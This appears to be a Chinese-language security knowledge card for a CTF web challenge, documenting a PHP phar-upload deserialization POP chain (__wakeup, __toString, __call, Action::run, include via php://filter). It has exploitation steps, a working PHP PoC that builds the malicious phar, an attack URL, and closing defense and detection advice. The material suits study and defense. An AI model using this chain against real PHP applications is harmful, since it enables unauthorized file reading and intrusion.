---
id: web-php-deserialization-phar-wakeup-pregmatch-tostring-call-include-filter
title: Phar 上传 + POP 链：__wakeup 的 preg_match 把对象当字符串触发 __toString，经 __call/call_user_func_array 调 Action::run 用 include(php://filter) 读 flag
type: scenario
domain: web
path: web/php/deserialization
technique: phar-wakeup-pregmatch-tostring-call-include-filter
aliases:
- Bilibili 2022 1024 第二题
- Show Content Action POP 链
- preg_match 触发 __toString
- __call call_user_func_array 跳板
- phar 上传 file_exists 触发
- php://filter 读 flag
tags:
- php
- phar
- deserialization
- pop-chain
- file-upload
- preg-match
- tostring
- call-user-func-array
- file-inclusion
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V802
  verified_at: '2026-11-15T06:12:14+08:00'
  notes: '已对照原文全文与13张本地截图核对：图04/05 upload.php 后缀白名单+file_exists(c)、图06 Action::run 的 include、图08 Content::__call call_user_func_array、图10/12 Show::__wakeup preg_match 触发 __toString、图13 getFormatter formatters["reset"] 直返 array($a,"run")、id 字符串 0 的严格/宽松比较绕过与 php://filter base64 读 /tmp/flag.php 均一致。修正一处正文：__toString 无返回值时 preg_match 并非不抛异常（PHP 7.3 实测 Catchable fatal: must return a string value），但 reset 副作用链先执行，include 已完成；已改为准确表述。dedup 除自身外均 related/new（含 wakeup-pregmatch-tostring-get-invoke-read 等），dup-scan 无相关 pair；CTF 环境无受影响版本。未验证点：未在目标 PHP 版本完整复现 phar 上传链'
---

## 一句话结论

在「图片后缀上传 + `file_exists($_GET['c'])`」的 PHP 题中，上传一个改名为 `.jpg` 的 phar 文件，再让 `c=phar://upload/<文件名>/flag.txt` 触发 metadata 反序列化：`Show::__wakeup` 的 `preg_match()` 把对象属性当字符串转换、触发内层 `Show::__toString`，其 `$this->str->reset()` 调到不存在的 `Content::reset` 触发 `__call`，`call_user_func_array($this->getFormatter('reset'))` 最终执行 `Action::run()`，其 `include($this->checkAccess)` 用 `php://filter` 读取 `/tmp/flag.php`。

## 原理

- **phar 触发点**：`upload.php` 的 GET 分支先 `include("5d47c5d8a6299792.php")`，再对完全可控的 `$_GET['c']` 执行 `file_exists($fpath)`。`file_exists` 属 phar 流包装器会解析 metadata 的函数，路径写成 `phar://upload/xxx.jpg/flag.txt` 即在文件存在性检查时反序列化 metadata。
- **上传点**：POST 分支只校验 `pathinfo` 后缀在 `jpg/gif/jpeg/png` 白名单内，并用时间戳 + 随机数重命名后 `move_uploaded_file` 到 `upload/`；phar 内容不要求 `.phar` 后缀，改名为 `.jpg` 即可上传，响应会回显保存路径。
- **第一跳 `Show::__wakeup` → `Show::__toString`**：`__wakeup` 里 `preg_match("/gopher|phar|http|file|ftp|dict|\.\./i", $this->source)` 需要字符串参数；若 `$this->source` 是对象，PHP 会调用其 `__toString()` 做类型转换。把外层 Show 的 `source` 指向另一个 Show 对象，即利用「过滤函数本身」触发内层 `__toString`；`__toString` 先执行 `reset()` 副作用链，之后因未返回字符串可能触发 catchable fatal/TypeError，但此时 POP 链（含 include）已执行完毕。
- **第二跳 `Show::__toString` → `Content::__call`**：`__toString` 执行 `$this->str->reset()`；把 `str` 设为 Content 对象，而 Content 没有 `reset()` 方法，触发 `Content::__call('reset', [])`。
- **第三跳 `Content::__call` → `call_user_func_array`**：`__call` 调用 `call_user_func_array($this->getFormatter($name), $arguments)`；`getFormatter('reset')` 在 `isset($this->formatters['reset'])` 为真时直接返回该值，把 `formatters['reset']` 设为 `array($action, 'run')`，即相当于 `call_user_func_array(array($action, 'run'), [])`，调用 `Action::run()`。
- **终点 `Action::run` → include**：`run()` 只拦截 `checkAccess` 含 `upload`/`log` 的路径，然后 `if ($this->id !== 0 && $this->id !== 1)` 进入 switch；`id` 设为字符串 `'0'` 时两个严格比较都为真，而 `switch` 的宽松比较匹配 `case 0`，于是执行 `include($this->checkAccess)`。把 `checkAccess` 设为 `PHP://filter/read=convert.base64-encode/resource=/tmp/flag.php` 即可回显 base64 编码的 flag。
- **为什么用 `'0'` 而不是 `0`**：若 `id` 为整数 `0`，`!== 0` 为假，整个 if 被跳过；字符串 `'0'` 同时满足「不等于整数 0/1」与「case 0 宽松匹配」，这是强弱比较差异的利用。

## 触发条件

- 存在可上传图片后缀文件的入口，phar 文件可落到已知路径。
- 存在对用户可控路径调用 `file_exists`/`is_dir` 等 phar 触发函数，且前缀可为 `phar://`。
- 目标类中有 `__wakeup` 里 `preg_match` 可控属性、`__toString` 调未定义方法、`__call` 里 `call_user_func_array`、以及最终的危险 `include`/文件操作 sink，形成可用对象图。
- 创建 phar 的环境需 `phar.readonly = Off`（仅影响本地生成，不影响目标）。

## 利用步骤

1. 本地用 PHP 构造对象图并生成 phar：外层 Show 的 `source` 指向内层 Show；内层 Show 的 `str` 是 Content，`formatters['reset'] = [Action 对象, 'run']`；Action 的 `checkAccess` 为 php://filter 过滤链，`id` 为字符串 `'0'`。
2. `setStub('<?php __HALT_COMPILER();?>')`、`setMetadata($obj)`、`addFromString('flag.txt','x')`、`stopBuffering()` 生成 `.phar`。
3. 把文件改名为 `.jpg` 上传，从响应取得 `upload/<时间戳><随机数>.jpg` 路径。
4. 请求 `upload.php?c=phar://upload/<文件名>.jpg/flag.txt`，`file_exists` 解析 phar metadata 并反序列化，POP 链执行到 `include`。
5. 页面输出 `php://filter` base64 编码后的 `/tmp/flag.php` 内容，解码得到 flag。

## PoC

```php
<?php
class Action {
    protected $checkAccess;
    protected $id;
    public function __construct() {
        $this->checkAccess = 'PHP://filter/read=convert.base64-encode/resource=/tmp/flag.php';
        $this->id = '0'; // 必须是字符串，0 会被 !== 0 短路
    }
}
class Content {
    public $formatters;
    public function __construct() {
        $a = new Action();
        $this->formatters = array('reset' => array($a, 'run'));
    }
}
class Show {
    public $source;
    public $str;
    public function __construct() {
        $this->str = new Content();
    }
}
$a = new Show();          // 内层：被 preg_match 转字符串
$b = new Show();          // 外层：phar metadata 根对象
$b->source = $a;
$p = new Phar('1234.phar');
$p->startBuffering();
$p->setStub('<?php __HALT_COMPILER();?>');
$p->setMetadata($b);
$p->addFromString('flag.txt', 'x');
$p->stopBuffering();
```

上传后将 `1234.phar` 改名为 `.jpg`，再访问：

```text
http://target/upload.php?c=phar://upload/<上传后的文件名>.jpg/flag.txt
```

## 变体与关联

- 入口同样是「`__wakeup` 的 `preg_match` 把对象转字符串」，但链与 sink 不同的实例见 [[web-php-deserialization-wakeup-pregmatch-tostring-get-invoke-read]]；本卡中间是 `__toString→__call→call_user_func_array` 的任意方法调用跳板，落到文件包含。
- 六种魔术方法接力（`__destruct→__set→__toString→__get→__isset→__call→__invoke`）的通用构造见 [[web-php-deserialization-destruct-set-tostring-get-isset-call-invoke-eval]]；`call_user_func` 作 sink 的四跳链见 [[web-php-deserialization-destruct-tostring-get-invoke-call-user-func]]。
- phar 上传 + 用户可控路径触发反序列化的通用形式见 [[web-php-deserialization-phar-read-uploaded-image-pop-chain]]；phar 可触发的文件函数清单（file_exists/is_dir/stat/parse_ini_file 等）在本卡链中也适用。
- `php://filter` 读源码时可用 `convert.base64-encode` 防止 PHP 代码被解析，也可换 `resource=/tmp/flag.php` 直接包含。

## 检测与防御

- 防御：不要对用户可控字符串直接调用 `file_exists` 等文件函数；先限制路径前缀与实际目录（`realpath` + 白名单），拒绝 `phar://` 等流包装器。
- 防御：上传点不能只校验后缀；用 `getimagesize`/重编码校验真实图片，随机文件名 + 禁止 Web 访问上传目录，或把上传目录放在 Web 根之外。
- 防御：代码中避免 `__wakeup`/`__toString` 把可控属性交给 `preg_match`、`isset`、字符串拼接等会触发类型转换的函数；`__call` 中不要用 `call_user_func_array` 调用任意可控 callable。
- 防御：生产环境可 `stream_wrapper_unregister('phar')` 或禁用不必要流包装器；开启 `phar.readonly` 仅限制创建，不阻止解析。
- 检测：请求参数中出现 `phar://`、`php://filter`；上传文件为图片后缀但文件头是 `<?php __HALT_COMPILER` 或含 phar manifest；`include`/`file_exists` 调用链参数来自 `$_GET` 的审计告警。
- 检测：反序列化入口异常（`file_exists` 后立即出现 include/文件读取）、上传目录内出现小体积非图片文件。
